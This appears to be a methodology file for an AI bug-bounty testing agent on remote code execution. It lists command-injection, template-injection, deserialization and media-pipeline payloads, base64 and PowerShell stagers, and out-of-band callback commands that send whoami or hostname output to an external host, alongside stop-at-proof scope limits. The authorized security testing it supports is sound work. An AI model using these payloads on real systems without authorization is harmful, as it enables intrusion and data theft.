---
name: rce
description: RCE testing covering command injection, deserialization, template injection, and code evaluation
---

# RCE

Remote code execution leads to full server control when input reaches code execution primitives: OS command wrappers, dynamic evaluators, template engines, deserializers, media pipelines, and build/runtime tooling. Focus on quiet, portable oracles and chain to stable shells only when needed.

## Attack Surface

**Command Execution**
- OS command execution via wrappers (shells, system utilities, CLIs)

**Dynamic Evaluation**
- Template engines, expression languages, eval/vm

**Deserialization**
- Insecure deserialization and gadget chains across languages

**Media Pipelines**
- ImageMagick, Ghostscript, ExifTool, LaTeX, ffmpeg

**SSRF Chains**
- Internal services exposing execution primitives (FastCGI, Redis)

**Container Escalation**
- App RCE to node/cluster compromise via Docker/Kubernetes

## Detection Channels

### Time-Based

**Unix**
- `;sleep 1`, `` `sleep 1` ``, `|| sleep 1`
- Gate delays with short subcommands to reduce noise

**Windows**
- CMD: `& timeout /t 2 &`, `ping -n 2 127.0.0.1`
- PowerShell: `Start-Sleep -s 2`

### OAST

Use `interactsh-client -v` in the sandbox to mint a unique callback
domain (`*.oast.fun`); substitute it for `attacker.tld` below. Each
invocation prints inbound DNS/HTTP hits to stdout in real time.

**DNS**
```bash
nslookup $(whoami).xyz.oast.fun
```

**HTTP**
```bash
curl https://xyz.oast.fun/$(hostname)
```

### Output-Based

**Direct**
```bash
;id;uname -a;whoami
```

**Encoded**
```bash
;(id;hostname)|base64
```

## Key Vulnerabilities

### Command Injection

**Delimiters and Operators**
- Unix: `; | || & && `cmd` $(cmd) $() ${IFS}` newline/tab
- Windows: `& | || ^`

**Argument Injection**
- Inject flags/filenames into CLI arguments (e.g., `--output=/tmp/x`, `--config=`)
- Break out of quoted segments by alternating quotes and escapes
- Environment expansion: `$PATH`, `${HOME}`, command substitution
- Windows: `%TEMP%`, `!VAR!`, PowerShell `$(...)`
- When a shell-free subprocess (`execve`/`subprocess.run([...])`) receives a user-controlled argument, load `argument_injection` to test option smuggling and any separately identified argv or secondary-parser boundary.

**Path and Builtin Confusion**
- Force absolute paths (`/usr/bin/id`) vs relying on PATH
- Use builtins or alternative tools (`printf`, `getent`) when `id` is filtered
- Use `sh -c` or `cmd /c` wrappers to reach the shell

**Evasion**
- Whitespace/IFS: `${IFS}`, `$'\t'`, `<`
- Token splitting: `w'h'o'a'm'i`, `w"h"o"a"m"i`
- Variable building: `a=i;b=d; $a$b`
- Base64 stagers: `echo payload | base64 -d | sh`
- PowerShell: `IEX([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...)))`

### Template Injection

Identify server-side template engines: Jinja2/Twig/Blade/Freemarker/Velocity/Thymeleaf/EJS/Handlebars/Pug

**Minimal Probes** (fingerprinting and per-version gadgets: `ssti`)
```
Jinja2: {{7*7}} → {{lipsum.__globals__.os.popen('id').read()}}
Twig 2/3 (no sandbox): {{7*7}} → {{['id']|filter('system')}}
Freemarker: ${7*7} → <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
EJS: <%= global.process.mainModule.require('child_process').execSync('id') %>
```

### Deserialization and EL

**Java**
- Gadget chains via CommonsCollections/BeanUtils/Spring
- Tools: `ysoserial` (prove with `URLDNS` to an interactsh host first: no gadget needed, DNS hit = deserialization), `phpggc` for PHP (`/opt/phpggc`)
- JNDI/LDAP chains (Log4Shell-style) when lookups are reachable (`jndi_injection`)

**.NET**
- BinaryFormatter/DataContractSerializer
- APIs accepting untrusted ViewState without MAC

**PHP**
- `unserialize()` and PHAR metadata
- Autoloaded gadget chains in frameworks and plugins

**Python/Ruby**
- pickle, `yaml.load`/`unsafe_load`, Marshal
- Auto-deserialization in message queues/caches

**Expression Languages**
- OGNL/SpEL/MVEL/EL reaching Runtime/ProcessBuilder/exec

### Media and Document Pipelines

**ImageMagick/GraphicsMagick**
- policy.xml may limit delegates; still test legacy vectors
```
push graphic-context
fill 'url(https://x.tld/a"|id>/tmp/o")'
pop graphic-context
```

**Ghostscript**
- PostScript in PDFs/PS: `%pipe%id` file operators

**ExifTool**
- Crafted metadata invoking external tools or library bugs

**LaTeX**
- `\write18`/`--shell-escape`, `\input` piping; pandoc filters

**ffmpeg**
- concat/protocol tricks mediated by compile-time flags

### SSRF to RCE

**FastCGI**
- `gopher://` to php-fpm (build FPM records to invoke system/exec)

**Redis**
- `gopher://` reaches it; proof is a harmless command's reply (`INFO server`, `PING`) — writing cron, `authorized_keys`, the webroot or loading a module changes the target and is not needed

**Admin Interfaces**
- Jenkins script console, Spark UI, Jupyter kernels reachable internally

### Container and Kubernetes — describe, do not escape

After a proven RCE, one read-only look decides how you describe the blast
radius: `ls /.dockerenv`, `cat /proc/1/cgroup`, `ls /var/run/secrets/kubernetes.io/serviceaccount/`,
`ls -l /var/run/docker.sock`. Report what exists (a service-account token,
a mounted docker socket, privileged mode) as impact. Do not read the token, call
the Kubernetes API or kubelet, touch the docker socket or `core_pattern`: those
are escapes into infrastructure the program did not ask you to compromise
(`host/sandbox_escape` §1 for the fingerprints).

## Bypass Techniques

**Encoding Differentials**
- URL encoding, Unicode normalization, comment insertion, mixed case
- Request smuggling to reach alternate parsers

**Binary Alternatives**
- Absolute paths and alternate binaries (busybox, sh, env)
- Windows variations (PowerShell vs CMD)
- Constrained language bypasses

## After execution — stop at proof

No privilege escalation, persistence, lateral movement, credential reads or
cloud-metadata calls on a bug-bounty target (`exploitation/post_exploitation`).
One harmless command proves RCE; everything beyond it adds risk and no payout.

## Testing Methodology

1. **Identify sinks** - Command wrappers, template rendering, deserialization, file converters, report generators, plugin hooks
2. **Establish oracle** - Timing, DNS/HTTP callbacks, or deterministic output diffs (length/ETag)
3. **Confirm context** - one command: `id; hostname` (Windows: `whoami & hostname`)
4. **Stop and report** - the oracle pair, the command output, the request

## False Positives

- Only crashes or timeouts without controlled behavior
- Filtered execution of a limited command subset with no attacker-controlled args
- Sandboxed interpreters executing in a restricted VM with no IO or process spawn
- Simulated outputs not derived from executed commands

## Pro Tips

1. Prefer OAST oracles; avoid long sleeps—short gated delays reduce noise
2. When command injection is weak, pivot to file write or deserialization/SSTI paths
3. Treat converters/renderers as first-class sinks; many run out-of-process with powerful delegates
4. For Java/.NET, enumerate classpaths/assemblies and known gadgets; verify with out-of-band payloads
5. Confirm environment: PATH, shell, umask, SELinux/AppArmor, container caps
6. Keep payloads portable (POSIX/BusyBox/PowerShell) and minimize dependencies
7. Document the smallest exploit chain that proves durable impact; avoid unnecessary shell drops

## Tooling

- No reverse shells: the sandbox sits behind NAT, nothing on the internet can
  connect back to it, and a shell is never needed for proof. Use output in the
  response, an interactsh DNS/HTTP callback carrying the output, or timing.
- `commix -r req.txt -p <param> --batch --level=2 --technique=t,f` for
  systematic command-injection probing (time and file-based only, no shell
  stagers); confirm its hit by hand with the marker probe below.
- `ysoserial`, `phpggc` (`/opt/phpggc`) for deserialization payloads
  (`exploitation/deserialization_gadgets`).

## Probe → signal

Prove execution with a **harmless, unique** marker, never a shell first.

| Context | Probe | Vulnerable signal |
|---|---|---|
| OS command in a parameter | `;echo BAZ$((6*7))`, `$(echo BAZ$((6*7)))`, `` `id` ``, `| id`, `%0aid` | `BAZ42` / `uid=` in the response |
| Blind | `;nslookup $(whoami).<id>.oast` / `;sleep 7` | interactsh DNS hit with the user name / 7 s delay vs 0 s control (`exploitation/blind_oob_exploitation`) |
| Argument injection (no shell) | `--output=/tmp/x`, `-oProxyCommand=`, `--exec`, git `--upload-pack=` | option interpreted (`argument_injection`) |
| Code eval (Python/JS/Ruby/PHP) | `__import__('os').popen('id').read()`, `require('child_process').execSync('id')`, `` `id` ``, `system('id')` | output reflected |
| Template engines | see `ssti` | |
| Deserialization | see `insecure_deserialization` / `exploitation/deserialization_gadgets` | |
| File upload / write | executable written to webroot | see `insecure_file_uploads` |
| Known product CVE | version-gated PoC | see `exploitation/version_1day` |

## Real-world patterns

`search_disclosed_reports(query="rce <feature>", vuln_class="rce")`:

- X/Twitter #591295 — potential pre-auth RCE on a VPN appliance ($20,160).
- GitLab #658013 — git flag injection → file overwrite → RCE ($12,000); #587854 — local file overwrite leading to command execution.
- Shopify #422944 — RCE through bulk customer update.
- Semrush #403417, Starbucks #506646 — RCE via file upload.

### From the disclosed-report library

Patterns the highest-paid public reports in this class share (query `search_disclosed_reports` for the full write-ups):

- **Importers are the top RCE surface.** Imports that turn remote API responses into objects (method/attribute injection reaching Redis or shell), archive validators that build shell commands from file names, and bulk imports — the $33k reports.
- **Argument injection into git and CLI tools.** A `ref`, branch or path parameter starting with `--` (`--output=/path`) passed to `git` or another binary.
- **Filter languages compiled to code.** JSON filter arguments passed to query libraries that support `$where`/function strings (`sift`, Mongo-style filters).
- **Markup renderers with unsafe extensions.** Wiki and document formats rendered by libraries with inline options or embedded interpreters.
- **Content-sniffing processors.** Metadata strippers and converters that pick the parser from file content, not extension (see `insecure_file_uploads`).

## Proof standard (Baz)

- One command, harmless output: `id`, `hostname`, `whoami` (Windows), or a marker computation. Capture via `evidence_steps` (`expect: "uid="`).
- Fingerprint the context (container vs host — `host/sandbox_escape` §1) before claiming "server compromise".
- Cleanup notes and the `untested` line from `exploitation/post_exploitation`.
- Blind: a DNS hit whose label carries command output (`$(whoami)`) beats a bare delay.

## Triage reality

- Rejected: "RCE" in your own sandbox/notebook feature by design, client-side code execution called RCE, self-only execution in a browser.
- Critical: any server-side command/code execution on the target's infrastructure; pre-auth raises payouts substantially.
## Tells from disclosed reports
- **Image and media pipelines:** ImageMagick/Ghostscript via PostScript renamed to `.gif` (Basecamp $5k, Semrush), ExifTool DjVu (GitLab $20k).
- **Markup engines with options:** Kramdown inline `{::options}` (GitLab $20k), wiki renderers, server-side Jinja2 or Twig (Uber $10k).
- **Query objects into libraries:** GraphQL `filter` into `sift` with `$where` (Mozilla unauthenticated RCE $12k), Elasticsearch painless via sort.
- **Argument and shell injection in helpers:** archive size validation (`gzip -dc #{path}`, $33k), git flag injection via `ref`/directory names, chat slash commands (`$(…)`).
- **Managed-service configuration:** Grafana SMTP CRLF into `rendering_args`, Kafka Connect JAAS/JNDI, Flink `jars/{id}/plan`, JDBC URL parameters.
- **Dependency confusion** (PayPal $30k, LY $11.5k, Uber $9k, Yelp pip): internal package names resolving from public registries.
- **Edge appliances with known CVEs:** Pulse VPN pre-auth file read chained to RCE ($20k), MobileIron, Exchange. Fingerprint first.
- **Exposed control planes:** Kubernetes API, Jenkins, Selenoid, JMX, Spring Actuator, debug consoles.
